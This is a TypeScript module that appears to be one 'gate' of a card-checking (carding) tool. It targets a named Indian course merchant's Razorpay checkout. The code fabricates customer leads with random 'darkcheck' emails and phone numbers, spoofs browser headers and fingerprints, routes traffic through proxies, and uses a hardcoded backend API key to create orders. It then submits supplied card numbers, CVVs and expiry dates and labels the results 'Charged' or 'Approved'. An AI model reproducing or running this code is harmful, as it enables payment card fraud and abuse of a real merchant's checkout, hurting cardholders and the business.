import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/razorpay/responses";
import {
  createClientFingerprint,
  createRazorpayClient,
  fetchCheckoutSession,
  fetchForex,
  fetchIin,
} from "@/gates/razorpay/client";
import type { RazorpayOrder } from "@/gates/razorpay/client";

const backendOrigin = "https://myappzbackend.com";
const leadUrl = `${backendOrigin}/functions/v1/checkout-capture-lead`;
const createCheckoutUrl = `${backendOrigin}/functions/v1/payment-orchestrator?action=create-checkout`;
const siteOrigin = "https://nsaiinstitute.in";
const checkoutOrigin = "https://pay.nsaiinstitute.in";
const productId = "199cde0b-601f-4a42-98c9-67f923110dcc";
const tenantId = "abbfeb0e-5470-43df-a934-ad21ed0db1b0";
const productName = "Create Pro-Level AI Videos | Live Online";
const successUrl = `${siteOrigin}/funnel/thank-you`;
const supabaseKey =
  "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJvbGUiOiJhbm9uIiwiaWF0IjoxNzk4MDUxMjA0LCJleHAiOjIxMTM0MTEyMDQsImp0aSI6IjA0ZDEwNjAwLTgzNzctNDVhMC04YmM1LTRiNTUzOTBhZWIxNiJ9.1astIA71qKRgzhwm_KgqybTgYRTK4AtVWy3MV7sHw1Q";
const fallbackAmount = 900;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

const emailDomains = ["gmail.com", "outlook.com", "indigobook.com"];

function pick<T>(list: readonly T[]): T {
  return list[Math.floor(Math.random() * list.length)] as T;
}

function randomDigits(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += String(Math.floor(Math.random() * 10));
  }
  return out;
}

function randomEmail(): string {
  return `darkcheck${randomDigits(8)}@${pick(emailDomains)}`;
}

function randomPhone(): string {
  return `+9180258${randomDigits(5)}`;
}

function randomToken(length: number): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789";
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += alphabet[Math.floor(Math.random() * alphabet.length)];
  }
  return out;
}

function backendHeaders(): Record<string, string> {
  return {
    accept: "*/*",
    "accept-language": "en-US,en;q=0.9",
    apikey: supabaseKey,
    authorization: `Bearer ${supabaseKey}`,
    "cache-control": "no-cache",
    "content-type": "application/json",
    origin: checkoutOrigin,
    pragma: "no-cache",
    priority: "u=1, i",
    referer: `${checkoutOrigin}/`,
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "cross-site",
    "user-agent": userAgent,
    "x-client-info": "supabase-js-web/2.95.3",
  };
}

function attribution(): Record<string, unknown> {
  const pageUrl = `${checkoutOrigin}/checkout/product/${productId}?template=1`;
  return {
    fbp: `fb.1.${Date.now()}.${randomDigits(15)}`,
    tracked_params: {
      screen_resolution: "1536x864",
      color_depth: 24,
      viewport_size: "1140x695",
      timezone: "Asia/Calcutta",
      timezone_offset: 330,
      language: "en-US",
      languages_list: "en-US,en",
      connection_type: "4g",
      is_tablet: false,
      is_mobile: false,
      browser: "Chrome",
      browser_version: "159.0.0.0",
      browser_engine: "Blink",
      os: "Windows",
      os_version: "10.0",
      referrer_domain: "nsaiinstitute.in",
      prefers_reduced_motion: false,
      prefers_color_scheme: "dark",
    },
    referrer: `${siteOrigin}/`,
    landing_url: pageUrl,
    landingPage: pageUrl,
    visitor_id: randomToken(17),
    session_id: randomToken(17),
  };
}

type ClientPayload = {
  readonly key?: unknown;
  readonly order_id?: unknown;
  readonly amount?: unknown;
  readonly currency?: unknown;
};

type NsaiOrder = {
  readonly order: RazorpayOrder;
  readonly keyId: string;
};

async function request(
  nativeFetch: typeof fetch,
  proxyUrl: string | undefined,
  url: string,
  init: RequestInit,
): Promise<Response> {
  if (!proxyUrl) {
    return nativeFetch(url, init);
  }
  return nativeFetch(url, { ...init, proxy: proxyUrl } as RequestInit & { proxy: string });
}

async function createOrder(
  nativeFetch: typeof fetch,
  proxyUrl: string | undefined,
): Promise<NsaiOrder> {
  const email = randomEmail();
  const phone = randomPhone();
  const name = "Rahul Sarkar";
  const pageUrl = `${checkoutOrigin}/checkout/product/${productId}?template=1`;
  const attr = attribution();

  const leadResponse = await request(nativeFetch, proxyUrl, leadUrl, {
    method: "POST",
    headers: backendHeaders(),
    body: JSON.stringify({
      product_id: productId,
      customer_name: name,
      customer_email: email,
      customer_phone: phone,
      template_num: 1,
      checkout_url: pageUrl,
      ad_tracking_values: {},
      attribution: attr,
    }),
  });
  await leadResponse.text();

  const checkoutResponse = await request(nativeFetch, proxyUrl, createCheckoutUrl, {
    method: "POST",
    headers: backendHeaders(),
    body: JSON.stringify({
      tenant_id: tenantId,
      gateway_code: "razorpay",
      amount: fallbackAmount / 100,
      currency: "INR",
      entity_type: "product",
      entity_id: productId,
      customer_name: name,
      customer_email: email,
      customer_phone: phone,
      product_name: productName,
      success_url: successUrl,
      page_url: pageUrl,
      error_url: pageUrl,
      metadata_json: attr,
      checkout_template: 1,
      customer_state: "Assam",
      customer_country: "India",
    }),
  });
  const checkoutText = await checkoutResponse.text();
  if (checkoutResponse.status >= 400) {
    throw new Error(`Checkout failed (${checkoutResponse.status})`);
  }
  let parsed: Record<string, unknown>;
  try {
    parsed = JSON.parse(checkoutText) as Record<string, unknown>;
  } catch {
    throw new Error("Invalid checkout response");
  }
  const clientPayload =
    parsed.client_payload && typeof parsed.client_payload === "object"
      ? (parsed.client_payload as ClientPayload)
      : undefined;
  const orderId = typeof clientPayload?.order_id === "string" ? clientPayload.order_id : "";
  const keyId = typeof clientPayload?.key === "string" ? clientPayload.key : "";
  if (!orderId || !keyId) {
    throw new Error("Checkout order details missing");
  }
  const amount =
    typeof clientPayload?.amount === "number" &&
    Number.isFinite(clientPayload.amount) &&
    clientPayload.amount > 0
      ? clientPayload.amount
      : fallbackAmount;
  const currency =
    typeof clientPayload?.currency === "string" && clientPayload.currency
      ? clientPayload.currency
      : "INR";
  return { order: { id: orderId, amount, currency }, keyId };
}

function formatAmount(amount: number, currency: string): string {
  const symbol = currency === "INR" ? "₹" : `${currency} `;
  const value = amount / 100;
  const text = Number.isInteger(value) ? String(value) : value.toFixed(2);
  return `${symbol}${text}`;
}

export const gate: GateModule = {
  command: "nsa",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;
    try {
      const { order, keyId } = await createOrder(nativeFetch, proxyUrl);
      const label = `Charged ${formatAmount(order.amount, order.currency)}`;

      const fingerprint = createClientFingerprint();
      const session = await fetchCheckoutSession(nativeFetch, proxyUrl, fingerprint);
      const iin = await fetchIin(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order.id,
        session.sessionToken,
        card.number,
      );
      const forex = await fetchForex(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order,
        session.sessionToken,
        keyId,
        iin,
      );

      const client = await createRazorpayClient({
        fetch: nativeFetch,
        proxyUrl,
        order,
        sessionToken: session.sessionToken,
        keyId,
        fingerprint,
        checkoutId: fingerprint.deviceId,
        iin,
        forex,
      });

      const payment = await client.pay({
        number: card.number,
        cvv: card.cvv,
        month: card.month,
        year: card.year,
      });

      if (payment.kind === "success") {
        return responses.charged(label);
      }
      if (payment.kind === "auth") {
        const auth = await client.completeAuth(payment.authUrl, payment.paymentId);
        if (auth.kind === "success") {
          return responses.charged(label);
        }
        if (auth.kind === "challenge") {
          return responses.approved(auth.description);
        }
        return classifyPayload({ error: { description: auth.description, reason: auth.reason } });
      }
      return classifyPayload({ error: { description: payment.description, reason: payment.reason } });
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};